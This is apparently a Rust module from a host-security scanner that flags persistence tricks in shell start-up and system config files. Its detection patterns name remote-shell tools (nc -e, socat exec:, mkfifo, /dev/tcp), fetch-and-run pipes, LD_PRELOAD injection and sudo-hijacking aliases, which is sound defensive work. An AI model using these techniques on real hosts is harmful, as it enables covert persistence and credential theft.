//! What a start-up or configuration file makes the host run, told by its text.
//!
//! Most changes to such files are ordinary work: an alias, a proxy, a limit.
//! What counts are the lines that run something.

/// So much of a file is looked through: from its start, and from its end,
/// where most things are added.
pub const MAX_TEXT: usize = 64 * 1024;
const MAX_LINES: usize = 4000;

/// The part of a file's content that is looked through.
pub fn text_of(b: &[u8]) -> String {
    if b.len() <= MAX_TEXT {
        return String::from_utf8_lossy(b).into_owned();
    }
    let (head, tail) = (MAX_TEXT * 3 / 4, MAX_TEXT / 4);
    format!(
        "{}\n{}",
        String::from_utf8_lossy(&b[..head]),
        String::from_utf8_lossy(&b[b.len() - tail..])
    )
}

// ------------------------------------------------------------- shell lines

/// One command of a line, and what stands before it.
#[derive(Clone, Debug, Default)]
pub(in crate::detect) struct Cmd<'a> {
    /// "", ";", "&", "|", "$(", "<(", "`" ...
    pub(super) after: &'static str,
    pub(super) words: Vec<&'a str>,
    /// It is started and left running.
    pub(super) left: bool,
}

fn words(s: &str) -> Vec<&str> {
    s.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\''))
        .filter(|w| !w.is_empty() && *w != "\\")
        .collect()
}

/// The commands of a line. Quotes are no obstacle: what `sh -c "..."` or an
/// alias holds is a command as well.
fn commands_of(line: &str) -> Vec<Cmd<'_>> {
    let b = line.as_bytes();
    let mut out: Vec<Cmd> = vec![Cmd::default()];
    let (mut from, mut i) = (0, 0);
    // (`${HOME}` is one word.)
    let mut name = false;
    while i < b.len() {
        let two = b.get(i..i + 2).unwrap_or_default();
        // (`>&2`, `&>file`)
        let redirects = b[i] == b'&'
            && (i > 0 && matches!(b[i - 1], b'>' | b'<') || b.get(i + 1) == Some(&b'>'));
        let (sep, len) = match two {
            b"$(" => ("$(", 2),
            b"<(" => ("<(", 2),
            b"||" | b"&&" => (";", 2),
            _ => match b[i] {
                b'|' => ("|", 1),
                b';' | b'{' | b'}' | b'(' | b')'
                    if !(b[i] == b'{' && i > 0 && b[i - 1] == b'$') =>
                {
                    (";", 1)
                }
                b'`' => ("`", 1),
                b'&' if !redirects => ("&", 1),
                _ => {
                    name = b[i] == b'{' || name && b[i] != b' ';
                    i += 1;
                    continue;
                }
            },
        };
        if b[i] == b'}' && name {
            i += 1;
            continue;
        }
        name = false;
        if let Some(c) = out.last_mut() {
            c.words = words(&line[from..i]);
            c.left = sep == "&";
        }
        out.push(Cmd {
            after: sep,
            ..Cmd::default()
        });
        i += len;
        from = i;
    }
    if let Some(c) = out.last_mut() {
        c.words = words(&line[from..]);
    }
    out
}

pub(in crate::detect) fn base(w: &str) -> &str {
    w.rsplit('/').next().unwrap_or(w)
}

/// `NAME=value`
pub(in crate::detect) fn assigns(w: &str) -> bool {
    w.split_once('=').is_some_and(|(n, _)| {
        !n.is_empty()
            && !n.starts_with(|c: char| c.is_ascii_digit())
            && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// Words that only change how the command after them is run.
pub(super) const AHEAD: &[&str] = &[
    "sudo", "doas", "env", "command", "builtin", "nohup", "setsid", "exec", "time", "nice",
    "ionice", "then", "do", "else", "elif", "!", "if", "while", "until", "busybox", "stdbuf",
    "timeout", "eval", "-",
];

/// Is the next word the value of this option? `sudo -u ann x`, `nice -n 5 x`,
/// but `sudo -n x`.
fn takes_value(ahead: &str, option: &str) -> bool {
    let (short, long): (&str, &[&str]) = match ahead {
        "sudo" | "doas" => (
            "ugCDhpRrTtU",
            &["user", "group", "host", "prompt", "chdir", "role", "type"],
        ),
        "env" => ("uC", &["unset", "chdir"]),
        "nice" => ("n", &["adjustment"]),
        "ionice" => ("cnpPu", &["class", "classdata"]),
        "stdbuf" => ("ioe", &["input", "output", "error"]),
        "timeout" => ("ks", &["kill-after", "signal"]),
        "time" => ("fo", &["format", "output"]),
        "exec" => ("a", &[]),
        _ => ("", &[]),
    };
    match option.strip_prefix("--") {
        Some(name) => long.contains(&name),
        // (`sudo -nu ann`; in `-uann` it has it already.)
        None => option.find(|c| short.contains(c)) == option.len().checked_sub(1),
    }
}

impl<'a> Cmd<'a> {
    pub(in crate::detect) fn of(words: Vec<&'a str>) -> Cmd<'a> {
        Cmd {
            words,
            ..Cmd::default()
        }
    }

    /// The program and its arguments, without what stands ahead of it.
    pub(in crate::detect) fn program(&self) -> Option<(&'a str, &[&'a str])> {
        let mut i = 0;
        while let Some(w) = self.words.get(i) {
            let ahead = AHEAD.contains(&base(w));
            if !ahead && !assigns(w) {
                return Some((w.trim_start_matches('\\'), &self.words[i + 1..]));
            }
            i += 1;
            while ahead
                && self
                    .words
                    .get(i)
                    .is_some_and(|o| o.starts_with('-') && o.len() > 1)
            {
                i += 1 + usize::from(takes_value(base(w), self.words[i]));
            }
            // `timeout 5 x`
            if base(w) == "timeout" {
                i += 1;
            }
        }
        None
    }

    /// Is this where a command stands, and not an argument or a value?
    /// (`x=$(curl ...)` and `echo $(curl ...)` run nothing they fetched.)
    fn runs_what_follows(&self) -> bool {
        self.words.last().is_none_or(|w| {
            matches!(*w, "-c" | "-ic" | "-lc" | "-ec" | "source" | ".") || AHEAD.contains(&base(w))
        })
    }
}

fn is_shell(name: &str) -> bool {
    [
        "sh", "bash", "dash", "zsh", "ksh", "ash", "mksh", "fish", "csh", "tcsh",
    ]
    .contains(&name)
}

pub(super) fn is_interpreter(name: &str) -> bool {
    ["python", "perl", "ruby", "php", "node", "lua"]
        .iter()
        .any(|p| {
            name.strip_prefix(p)
                .is_some_and(|v| v.chars().all(|c| c.is_ascii_digit() || c == '.'))
        })
}

/// Gets something from the network, or makes a program out of text.
fn fetches(c: &Cmd) -> bool {
    let Some((p, args)) = c.program() else {
        return false;
    };
    let has = |o: &[&str]| args.iter().any(|a| o.contains(a));
    match base(p) {
        "curl" | "wget" | "fetch" | "aria2c" | "lwp-request" | "http" => true,
        "base64" | "base32" => has(&["-d", "-di", "--decode"]),
        "xxd" => has(&["-r", "-p", "-ps", "-r-p", "-rp"]),
        "openssl" => has(&["-d", "s_client"]),
        "nc" | "ncat" | "netcat" => true,
        "lynx" => has(&["-source", "-dump"]),
        _ => false,
    }
}

/// Takes its commands from what is piped into it.
fn reads_commands(c: &Cmd) -> bool {
    let Some((p, args)) = c.program() else {
        return false;
    };
    let p = base(p);
    if is_shell(p) {
        return !args.iter().any(|a| {
            a.starts_with('-') && !a.starts_with("--") && a.contains('c') && a.len() <= 4
        });
    }
    // (`| python3 -m json.tool`, `| perl -ne ...`)
    is_interpreter(p) && args.first().is_none_or(|a| *a == "-" || a.starts_with(['>', '2']))
        // fish: `curl ... | source`
        || p == "source"
        || p == "xargs" && args.iter().any(|a| is_shell(base(a)))
}

const TEMP: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

pub(super) fn in_temp(p: &str) -> bool {
    TEMP.iter().any(|d| p.starts_with(d))
}

/// Without the home in front, if it is in one.
fn below_home(p: &str) -> Option<&str> {
    for h in ["~/", "$home/", "${home}/", "/root/"] {
        if let Some(r) = p.strip_prefix(h) {
            return Some(r);
        }
    }
    p.strip_prefix("/home/")?.split_once('/').map(|(_, r)| r)
}

/// Is this a directory, or a program in one, that somebody hid? Tools keep
/// theirs in a hidden directory of the home, with a `bin` in it.
fn hidden(p: &str) -> bool {
    const USUAL: &[&str] = &[
        ".bin",
        ".scripts",
        ".venv",
        ".env",
        ".virtualenv",
        ".virtualenvs",
        ".direnv",
        ".git",
        ".tox",
        ".dotnet",
        ".meteor",
        ".local",
        ".cargo",
        ".nvm",
        ".npm",
        ".asdf",
    ];
    let home = below_home(p);
    if home.is_none() && !p.starts_with('/') {
        return false;
    }
    let parts: Vec<&str> = home
        .unwrap_or(p)
        .split('/')
        .filter(|c| !c.is_empty())
        .collect();
    let Some(at) = parts
        .iter()
        .rposition(|c| c.starts_with('.') && !matches!(*c, "." | "..") && !USUAL.contains(c))
    else {
        return false;
    };
    home.is_none() || at > 0 || at + 1 == parts.len()
}

/// Directories that this line puts before the usual ones in $PATH.
fn first_in_path(l: &str) -> Vec<&str> {
    let mut lists: Vec<Vec<&str>> = Vec::new();
    let mut from = 0;
    while let Some(i) = l[from..].find("path").map(|i| i + from) {
        from = i + 4;
        if l[..i]
            .ends_with(|c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '$' | '{' | '/'))
        {
            continue;
        }
        let rest = &l[from..];
        if let Some(v) = rest.strip_prefix('=').or_else(|| rest.strip_prefix("+=")) {
            let (v, end): (&str, &[char]) = match v.chars().next() {
                Some(q @ ('"' | '\'')) => (&v[1..], if q == '"' { &['"'] } else { &['\''] }),
                Some('(') => (&v[1..], &[')']),
                _ => (v, &[' ', '\t', ';', '&']),
            };
            let v = v.split(end).next().unwrap_or("");
            // (On behind it: it can hold the word many times over.)
            from = l.len() - rest.len() + (v.as_ptr() as usize - rest.as_ptr() as usize) + v.len();
            let list = v.split([':', ' ', '\t']);
            lists.push(list.map(|e| e.trim_matches(['"', '\''])).collect());
        } else if rest.starts_with([' ', '\t'])
            && ["set", "setenv"].iter().any(|w| l.starts_with(w))
        {
            // csh and fish
            let v = rest.split(';').next().unwrap_or("");
            from += v.len();
            let list = v.split([':', ' ', '\t', '(', ')', '=']);
            lists.push(list.map(|e| e.trim_matches(['"', '\''])).collect());
        }
    }
    if let Some(r) = l.strip_prefix("fish_add_path ") {
        lists.push(
            r.split_whitespace()
                .filter(|w| !w.starts_with('-'))
                .collect(),
        );
    }
    let old = |e: &str| e.contains("$path") || e.contains("${path");
    lists
        .into_iter()
        .flat_map(|v| v.into_iter().take_while(move |e| !old(e)))
        .filter(|e| !e.is_empty())
        .collect()
}

/// Commands that ask for a password.
const ASKS: &[&str] = &["sudo", "su", "ssh", "passwd", "doas"];
/// Those, and what people have in their place.
const INSTEAD: &[&str] = &[
    "sudo", "su", "ssh", "passwd", "doas", "run0", "mosh", "autossh", "sshrc", "xxh", "et",
];

/// Is what an alias stands for the system's own command after all?
fn same_command(value: &str) -> bool {
    let words: Vec<&str> = value
        .split(|c: char| c.is_whitespace() || matches!(c, '"' | '\''))
        .filter(|w| !w.is_empty())
        .collect();
    let mut i = 0;
    while let Some(w) = words.get(i) {
        let set = assigns(w) && !w.starts_with("path=") && !w.starts_with("ld_");
        // `kitty +kitten ssh`
        if !set
            && ![
                "env", "command", "builtin", "exec", "kitty", "+kitten", "kitten",
            ]
            .contains(w)
        {
            break;
        }
        i += 1;
    }
    let Some(w) = words.get(i).map(|w| w.trim_start_matches('\\')) else {
        return false;
    };
    let own = !w.contains('/')
        || ["/usr/bin/", "/bin/"]
            .iter()
            .any(|d| w.strip_prefix(d) == Some(base(w)));
    let args = &words[i + 1..];
    // `alias sudo="sudo /tmp/x"`
    let mut given = args.iter().skip_while(|a| a.starts_with('-'));
    own && INSTEAD.contains(&base(w))
        && !value.contains(['|', '`', '>', '<', ';'])
        && !value.contains("$(")
        && !args.iter().any(|a| in_temp(a) || hidden(a))
        && (!matches!(base(w), "sudo" | "doas" | "run0")
            || !given.next().is_some_and(|a| a.contains('/')))
}

/// Does this function only pass on to the system's own command?
fn passes_on(name: &str, body: &str) -> bool {
    let mut b = body.to_string();
    for quiet in ["2>/dev/null", ">/dev/null", "&>/dev/null", "2>&1", ">&2"] {
        b = b.replace(quiet, " ");
    }
    let calls = [
        format!("command {}", name),
        format!("\\{}", name),
        format!("/usr/bin/{}", name),
        format!("/bin/{}", name),
        format!("kitten {}", name),
    ];
    let odd = [
        ">",
        "read ",
        "tee ",
        "curl",
        "wget",
        "nc ",
        "base64",
        "/tmp/",
        "/dev/",
        "/var/tmp/",
        "mail ",
        "logger",
        "eval",
        "python",
        "perl",
        "socat",
    ];
    calls.iter().any(|c| b.contains(c.as_str())) && !odd.iter().any(|o| b.contains(o))
}

/// Does this line put something else in the place of a command that asks for
/// a password? `rest`: the lines after it.
fn replaces(l: &str, rest: &[&str]) -> bool {
    for part in l.split([';', '&']).map(str::trim) {
        let Some(a) = part.strip_prefix("alias ") else {
            continue;
        };
        let a = a.trim_start_matches(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '-'));
        let Some(end) = a.find(|c: char| c == '=' || c.is_whitespace()) else {
            continue;
        };
        let value = a[end..].trim_matches(|c: char| c == '=' || c.is_whitespace());
        if ASKS.contains(&a[..end].trim_matches(['"', '\''])) && !same_command(value) {
            return true;
        }
    }
    for w in ASKS {
        let named = l
            .strip_prefix("function ")
            .map(str::trim_start)
            .and_then(|r| r.strip_prefix(w))
            .filter(|r| r.starts_with([' ', '(', '{', ';', '\t']) || r.is_empty());
        let plain = l
            .strip_prefix(w)
            .map(str::trim_start)
            .filter(|r| r.starts_with("()") || r.starts_with("( )"));
        let Some(first) = named.or(plain) else {
            continue;
        };
        let mut body = first.trim_start_matches(['(', ')', ' ', '{']).to_string();
        if !first.trim_end().ends_with('}') {
            for l in rest.iter().take(40).map(|l| l.trim()) {
                if l.starts_with('}') || l == "end" {
                    break;
                }
                body.push('\n');
                body.push_str(&l.to_ascii_lowercase());
            }
        }
        if !passes_on(w, &body) {
            return true;
        }
    }
    false
}

/// `chmod +x file`, `chmod 755 file`
pub(super) fn makes_program(c: &Cmd) -> bool {
    c.program().is_some_and(|(p, args)| {
        base(p) == "chmod"
            && args.first().is_some_and(|m| {
                m.contains('+') && m.contains('x')
                    || m.len() >= 3
                        && m.bytes().all(|b| b.is_ascii_digit())
                        && m.contains(['7', '5', '1'])
            })
    })
}

/// Does anything in here need a closer look? (Most lines do not.)
fn worth_a_look(l: &str) -> bool {
    [
        "/dev/", "/tmp", "/shm", "curl", "wget", "http", "fetch", "base64", "base32", "xxd",
        "openssl", "nc ", "ncat", "netcat", "socat", "mkfifo", "ld_", "alias", "function", "()",
        "( )", "path", "socket", "nohup", "setsid", "&", "lynx",
    ]
    .iter()
    .any(|w| l.contains(w))
}

/// Lines in a shell's start-up file that have no business there, and why.
pub fn odd_lines(text: &str) -> Vec<(String, &'static str)> {
    // (A line can go on in the next one.)
    let whole = text.replace("\\\r\n", " ").replace("\\\n", " ");
    let lines: Vec<&str> = whole.lines().take(MAX_LINES).collect();
    let mut out = Vec::new();
    for (i, l) in lines.iter().enumerate() {
        let l = l.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        let low = l.to_ascii_lowercase();
        if !worth_a_look(&low) {
            continue;
        }
        if let Some(why) = odd_line(&low, &lines[i + 1..]) {
            out.push((l.to_string(), why));
        }
    }
    out
}

/// Something in a shell's start-up file that has no business there.
pub fn suspicious(text: &str) -> Option<&'static str> {
    odd_lines(text).first().map(|(_, why)| *why)
}

/// The same for text that is a command line, or a setting with one in it.
pub fn odd_command(line: &str) -> Option<&'static str> {
    let l = line.trim().to_ascii_lowercase();
    let mut parts = vec![&*l];
    for c in [" ", "=", "exec ", "!"] {
        parts.extend(l.split_once(c).map(|(_, r)| r));
    }
    parts.into_iter().find_map(|c| {
        let c = c.trim_start_matches([' ', '\t', '"', '\'', '!', '-', '@', '+', '|']);
        let p = c.split_whitespace().next().unwrap_or("");
        let p = p.trim_matches(['"', '\'']);
        odd_line(c, &[]).or_else(|| {
            (hidden(p) || in_temp(p)).then_some("it runs a program from a hidden or temp directory")
        })
    })
}

/// Everything in these commands, those of the line `l`, that has no business in
/// a start-up file.
pub(super) fn odd(l: &str, cmds: &[Cmd]) -> Vec<&'static str> {
    let mut out: Vec<&'static str> = Vec::new();
    let has = |w: &str| l.contains(w);
    if has("/dev/tcp/") || has("/dev/udp/") {
        out.push("it opens a network connection");
    }
    let mut fetched = false;
    for (i, c) in cmds.iter().enumerate() {
        let before = i.checked_sub(1).and_then(|i| cmds.get(i));
        let gets = fetches(c);
        let run = match c.after {
            "|" => fetched && reads_commands(c),
            "$(" | "`" => gets && before.is_some_and(Cmd::runs_what_follows),
            "<(" => {
                gets && before.is_some_and(|b| {
                    b.words.iter().any(|w| {
                        matches!(*w, "source" | ".") || is_shell(base(w)) || is_interpreter(base(w))
                    })
                })
            }
            _ => false,
        };
        fetched |= gets;
        if run || fetched && makes_program(c) {
            out.push("it fetches or decodes something and runs it");
        }
        let Some((p, args)) = c.program() else {
            continue;
        };
        // `sh /tmp/x`, `. /tmp/x`
        let script = (is_shell(base(p)) || is_interpreter(base(p)) || matches!(p, "source" | "."))
            .then(|| args.iter().find(|a| !a.starts_with('-')))
            .flatten();
        let started = script.copied().unwrap_or(p);
        if in_temp(started) {
            out.push("it runs a file from a temp directory");
        }
        if (c.left
            || c.words
                .iter()
                .any(|w| matches!(base(w), "nohup" | "setsid")))
            && hidden(started)
        {
            out.push("it starts a hidden program and leaves it running");
        }
        let inline = args.iter().any(|a| {
            matches!(*a, "-c" | "-e" | "-r")
                || a.starts_with("-m") && a.len() > 2 && p.contains("perl")
        });
        if is_interpreter(base(p)) && inline && has("socket") {
            out.push("it opens a network connection");
        }
        let shell = args
            .iter()
            .any(|a| matches!(*a, "-e" | "-c" | "--exec" | "--sh-exec"));
        if matches!(base(p), "nc" | "ncat" | "netcat") && shell
            || base(p) == "socat" && has("exec:")
            || base(p) == "mkfifo"
        {
            out.push("it looks like a remote shell");
        }
    }
    out
}

fn odd_line(l: &str, rest: &[&str]) -> Option<&'static str> {
    if let Some(why) = odd(l, &commands_of(l)).first() {
        return Some(why);
    }
    if sets_preload(l) {
        return Some("it loads a library into every program");
    }
    if first_in_path(l)
        .iter()
        .any(|d| hidden(d.trim_end_matches('/')) || in_temp(&format!("{}/", d)))
    {
        return Some(
            "it lets programs from a hidden or temp directory take the place of the system's",
        );
    }
    replaces(l, rest)
        .then_some("it puts something else in the place of a command that asks for a password")
}

/// `export LD_PRELOAD=x`, `setenv LD_PRELOAD x`, `set -gx LD_PRELOAD x`
fn sets_preload(l: &str) -> bool {
    ["ld_preload", "ld_audit"].iter().any(|n| {
        l.match_indices(n).any(|(i, _)| {
            let rest = &l[i + n.len()..];
            let value = rest.strip_prefix('=').or_else(|| {
                let set = l.starts_with("set ") || l.starts_with("setenv ");
                rest.strip_prefix(' ').filter(|_| set)
            });
            // (`LD_PRELOAD= program` takes it away.)
            value.is_some_and(|v| {
                let v = v.trim_start_matches(['"', '\'']);
                !v.is_empty() && !v.starts_with([' ', ';'])
            })
        })
    })
}

// ------------------------------------------------------ configuration files

/// Does this variable make programs load or run other code?
fn loads_code(name: &str, value: &str) -> bool {
    let value = value.to_ascii_lowercase();
    let has = |any: &[&str]| any.iter().any(|w| value.contains(w));
    // (A directory of the application is nothing special.)
    let odd_dir = || {
        let mut dirs = value.split([':', ' ']);
        dirs.any(|d| hidden(d.trim_end_matches('/')) || in_temp(&format!("{}/", d)))
    };
    match name.to_ascii_uppercase().as_str() {
        n if n.starts_with("LD_") => {
            matches!(n, "LD_PRELOAD" | "LD_AUDIT") && !value.is_empty()
                || n == "LD_LIBRARY_PATH" && odd_dir()
        }
        "BASH_ENV" | "PROMPT_COMMAND" | "PYTHONSTARTUP" | "PERL5OPT" | "RUBYOPT" | "GCONV_PATH"
        | "PYTHONHOME" => !value.is_empty(),
        // (`ENV=production`)
        "ENV" => value.starts_with(['/', '~', '$', '.']),
        "NODE_OPTIONS" => has(&[
            "-r ",
            "--require",
            "--import",
            "--loader",
            "--experimental-loader",
        ]),
        "JAVA_TOOL_OPTIONS" | "_JAVA_OPTIONS" | "JDK_JAVA_OPTIONS" => {
            has(&["agent", "bootclasspath", "onoutofmemoryerror", "onerror"])
        }
        "GIT_SSH" | "GIT_SSH_COMMAND" => !same_command(&value),
        "PATH" | "PYTHONPATH" | "PERL5LIB" | "PERLLIB" | "RUBYLIB" | "NODE_PATH" => odd_dir(),
        _ => false,
    }
}

/// `NAME=value`, also with `export` in front.
fn variable_counts(w: &str) -> bool {
    let w = w.trim().trim_matches(['"', '\'']);
    let w = w.strip_prefix("export ").unwrap_or(w).trim_start();
    let Some((n, v)) = w.split_once('=') else {
        return false;
    };
    loads_code(n.trim(), v.trim().trim_matches(['"', '\'']))
}

/// `Environment="A=x y" B=z`
fn any_variable_counts(v: &str) -> bool {
    variable_counts(v) || v.split_whitespace().any(variable_counts)
}

/// Lines without comments, with the ones that go on joined.
fn lines(text: &str, comments: &[char]) -> Vec<String> {
    text.replace("\\\r\n", " ")
        .replace("\\\n", " ")
        .lines()
        .take(MAX_LINES)
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with(comments))
        .map(str::to_string)
        .collect()
}

/// In a file of this kind, the lines that make the host run something. `None`:
/// there is no such difference, all of the file counts.
pub fn commands(path: &str, text: &str) -> Option<Vec<String>> {
    let below = |dirs: &[&str]| {
        dirs.iter()
            .any(|d| path.starts_with(d) || path == d.trim_end_matches('/'))
    };
    let within = |part: &str| path.contains(part);
    let ends = |e: &str| path.ends_with(e);
    let pick = |comments: &[char], f: &dyn Fn(&str) -> bool| {
        Some(lines(text, comments).into_iter().filter(|l| f(l)).collect())
    };
    let first = |l: &str| {
        l.split_whitespace()
            .next()
            .unwrap_or("")
            .to_ascii_lowercase()
    };
    if below(&["/etc/apt/apt.conf", "/etc/apt/apt.conf.d/"]) {
        // (`#include` and `#clear` are no comments.)
        let l = lines(text, &[]);
        let l = l
            .into_iter()
            .filter(|l| !l.starts_with("//") && (!l.starts_with('#') || l.starts_with("#include")));
        return Some(l.filter(|l| apt_runs(l)).collect());
    }
    if below(&["/etc/dpkg/dpkg.cfg", "/etc/dpkg/dpkg.cfg.d/"]) {
        return pick(&['#'], &|l| {
            let l = l.to_ascii_lowercase();
            ["invoke", "logger", "admindir", "instdir", "root", "path-"]
                .iter()
                .any(|w| l.contains(w))
        });
    }
    if below(&["/etc/logrotate.conf", "/etc/logrotate.d/"]) {
        return pick(&['#'], &|l| {
            let w = first(l);
            [
                "prerotate",
                "postrotate",
                "firstaction",
                "lastaction",
                "preremove",
                "include",
            ]
            .contains(&&*w)
                || w.ends_with("compresscmd")
        });
    }
    if within("/udev/rules.d/") {
        return pick(&['#'], &|l| {
            let l = l.replace(' ', "").to_ascii_lowercase();
            [
                "run+=",
                "run=",
                "run:=",
                "run{",
                "program=",
                "import{program}",
                "systemd_wants",
                "systemd_user_wants",
            ]
            .iter()
            .any(|w| l.contains(w))
        });
    }
    if within("/modprobe.d/") || path == "/etc/modprobe.conf" {
        return pick(&['#'], &|l| {
            let w: Vec<&str> = l.split_whitespace().collect();
            matches!(first(l).as_str(), "install" | "remove")
                // The usual way to keep a module out.
                && !(w.len() == 3 && matches!(base(w[2]), "true" | "false"))
        });
    }
    if within("/modules-load.d/") || path == "/etc/modules" {
        return pick(&['#', ';'], &|_| true);
    }
    if within("/tmpfiles.d/") {
        return pick(&['#'], &tmpfile_counts);
    }
    if within("/etc/network/interfaces") {
        return pick(&['#'], &|l| {
            [
                "up",
                "down",
                "pre-up",
                "post-up",
                "pre-down",
                "post-down",
                "script",
            ]
            .contains(&&*first(l))
        });
    }
    if path == "/etc/environment" || within("/environment.d/") {
        return pick(&['#'], &variable_counts);
    }
    if within("/systemd/system.conf") || within("/systemd/user.conf") {
        return pick(&['#', ';'], &|l| {
            l.split_once('=')
                .is_some_and(|(k, v)| k.trim().ends_with("Environment") && any_variable_counts(v))
        });
    }
    if within("/systemd/") && within(".d/") && ends(".conf") {
        return pick(&['#', ';'], &drop_in_counts);
    }
    if within("sysctl.d/") || path == "/etc/sysctl.conf" {
        return pick(&['#', ';'], &sysctl_runs);
    }
    if within("/needrestart/") {
        return pick(&['#'], &|l| {
            l.contains('`')
                || l.split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
                    .any(|w| {
                        [
                            "system", "exec", "qx", "do", "require", "use", "eval", "open",
                            "unlink", "popen",
                        ]
                        .contains(&w)
                    })
        });
    }
    if ends(".pth") {
        // What Python itself looks for.
        return Some(
            text.lines()
                .filter(|l| l.starts_with("import ") || l.starts_with("import\t"))
                .map(str::to_string)
                .collect(),
        );
    }
    if below(&["/etc/default/", "/etc/sysconfig/", "/etc/conf.d/"]) {
        // (Shell scripts read most of these.)
        let odd = odd_lines(text).into_iter().map(|(l, _)| l);
        let mut out: Vec<String> = odd.collect();
        let more = lines(text, &['#'])
            .into_iter()
            .filter(|l| variable_counts(l));
        out.extend(more.filter(|l| !out.contains(l)).collect::<Vec<_>>());
        return Some(out);
    }
    if within("/binfmt.d/") {
        return pick(&['#', ';'], &|_| true);
    }
    if ends("/.vimrc") {
        // `:!command`, `system("command")`
        return pick(&['"'], &|l| l.contains('!') || l.contains("system("));
    }
    if ends("/.ssh/config") || within("/ssh_config") {
        return pick(&['#'], &ssh_runs);
    }
    if ends("/gitconfig") || ends("/.gitconfig") || within("/git/") {
        return pick(&['#', ';'], &git_runs);
    }
    None
}

fn apt_runs(l: &str) -> bool {
    let l = l.to_ascii_lowercase();
    let word = l.split(|c: char| !c.is_ascii_alphanumeric() && c != '-');
    [
        "invoke",
        "install-pkgs",
        "auto-detect",
        "autodetect",
        "#include",
        "options",
        "solver",
        "planner",
        "command",
        "allow-",
        "allowun",
        "trusted",
        "verify-",
        "check-valid",
        "bin::",
    ]
    .iter()
    .any(|w| l.contains(w))
        || word
            .into_iter()
            .any(|w| matches!(w, "dir" | "bin" | "cmd" | "methods"))
}

/// Files with content of their own in places that matter, and setuid modes.
fn tmpfile_counts(l: &str) -> bool {
    let w: Vec<&str> = l.split_whitespace().collect();
    let kind = w.first().and_then(|t| t.chars().next()).unwrap_or(' ');
    let path = w.get(1).copied().unwrap_or("").trim_matches('"');
    let mode = w
        .get(2)
        .copied()
        .unwrap_or("-")
        .trim_start_matches(['~', ':', '0']);
    let setuid = mode.len() == 4 && matches!(mode.as_bytes()[0], b'4'..=b'7');
    let matters = [
        "/etc",
        "/usr",
        "/bin",
        "/sbin",
        "/lib",
        "/boot",
        "/root",
        "/home",
        "/opt",
        "/var/spool/cron",
        "/proc",
        "/sys",
    ];
    setuid
        || matches!(kind, 'f' | 'F' | 'w' | 'C' | 'L')
            && matters.iter().any(|d| path.starts_with(d))
}

/// Which settings of a systemd drop-in change what a unit runs, or as whom.
fn drop_in_counts(l: &str) -> bool {
    let Some((k, v)) = l.split_once('=') else {
        return false;
    };
    let (k, v) = (k.trim(), v.trim());
    if v.is_empty() {
        return false;
    }
    match k {
        "Environment" => any_variable_counts(v),
        "User" | "Group" => matches!(v, "root" | "0"),
        "NoNewPrivileges" => matches!(v, "no" | "false" | "0" | "off"),
        "EnvironmentFile"
        | "AmbientCapabilities"
        | "PAMName"
        | "Unit"
        | "OnFailure"
        | "OnSuccess" => true,
        _ => k.starts_with("Exec") || k.starts_with("Root") || k.starts_with("Bind"),
    }
}

/// Settings of the kernel that name a program it starts, as root.
fn sysctl_runs(l: &str) -> bool {
    let Some((k, v)) = l.split_once('=') else {
        return false;
    };
    let k = k.trim().trim_start_matches('-').replace('/', ".");
    let v = v.trim();
    match k.as_str() {
        "kernel.core_pattern" => v.starts_with('|'),
        "kernel.modprobe" => !matches!(v, "" | "/sbin/modprobe" | "/usr/sbin/modprobe"),
        "kernel.poweroff_cmd" | "kernel.hotplug" | "kernel.uevent_helper" => v.starts_with('/'),
        _ => false,
    }
}

/// `ProxyCommand x`, `Match exec "x"`
fn ssh_runs(l: &str) -> bool {
    let mut w = l.splitn(2, |c: char| c.is_whitespace() || c == '=');
    let k = w.next().unwrap_or("").to_ascii_lowercase();
    let v = w.next().unwrap_or("").trim_matches([' ', '\t', '=', '"']);
    match k.as_str() {
        "proxycommand" | "localcommand" | "knownhostscommand" => {
            !v.is_empty() && !v.eq_ignore_ascii_case("none")
        }
        // (A library that ssh loads.)
        "pkcs11provider" | "securitykeyprovider" => v.contains('/') && !v.starts_with("/usr/lib"),
        "match" => v
            .to_ascii_lowercase()
            .split(|c: char| c.is_whitespace() || matches!(c, '=' | '"'))
            .any(|w| w.trim_start_matches('!') == "exec"),
        _ => false,
    }
}

/// A jump host or a proxy, the way everybody writes it.
pub fn usual_proxy(l: &str) -> bool {
    let mut w = l
        .split(|c: char| c.is_whitespace() || c == '=')
        .filter(|w| !w.is_empty());
    if !w
        .next()
        .is_some_and(|k| k.eq_ignore_ascii_case("proxycommand"))
    {
        return false;
    }
    let mut p = w.next().unwrap_or("");
    if p == "exec" {
        p = w.next().unwrap_or("");
    }
    let own = !p.contains('/')
        || [
            "/usr/bin/",
            "/bin/",
            "/usr/local/bin/",
            "/usr/lib/systemd/",
            "/opt/homebrew/bin/",
        ]
        .iter()
        .any(|d| p.strip_prefix(d) == Some(base(p)));
    let known = [
        "ssh",
        "nc",
        "ncat",
        "netcat",
        "connect",
        "connect-proxy",
        "corkscrew",
        "cloudflared",
        "aws",
        "gcloud",
        "tsh",
        "systemd-ssh-proxy",
        "proxytunnel",
        "step",
        "teleport",
        "ssm-session",
        "sss_ssh_knownhostsproxy",
    ];
    own && known.contains(&base(p))
        && !l.contains(['|', ';', '&', '`', '<', '>'])
        && !l.contains("$(")
        // (`ssh -o ProxyCommand=x`: a command in the command.)
        && l.to_ascii_lowercase().matches("proxycommand").count() == 1
}

/// `sshCommand = x`, `pager = x`, `x = !command`
fn git_runs(l: &str) -> bool {
    let Some((k, v)) = l.split_once('=') else {
        return false;
    };
    let (k, v) = (k.trim().to_ascii_lowercase(), v.trim().trim_matches('"'));
    if v.starts_with('!') {
        return true;
    }
    let plain = !v.contains(['/', ' ']) || matches!(v, "less -FRX" | "less -R");
    [
        "sshcommand",
        "pager",
        "fsmonitor",
        "hookspath",
        "editor",
        "askpass",
        "textconv",
        "clean",
        "smudge",
        "process",
        "command",
        "driver",
        "helper",
        "program",
        "cmd",
        "external",
        "uploadpack",
        "receivepack",
    ]
    .contains(&k.as_str())
        && !plain
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detect::extended::anything;

    #[test]
    fn what_does_not_belong_in_a_start_up_file() {
        for l in [
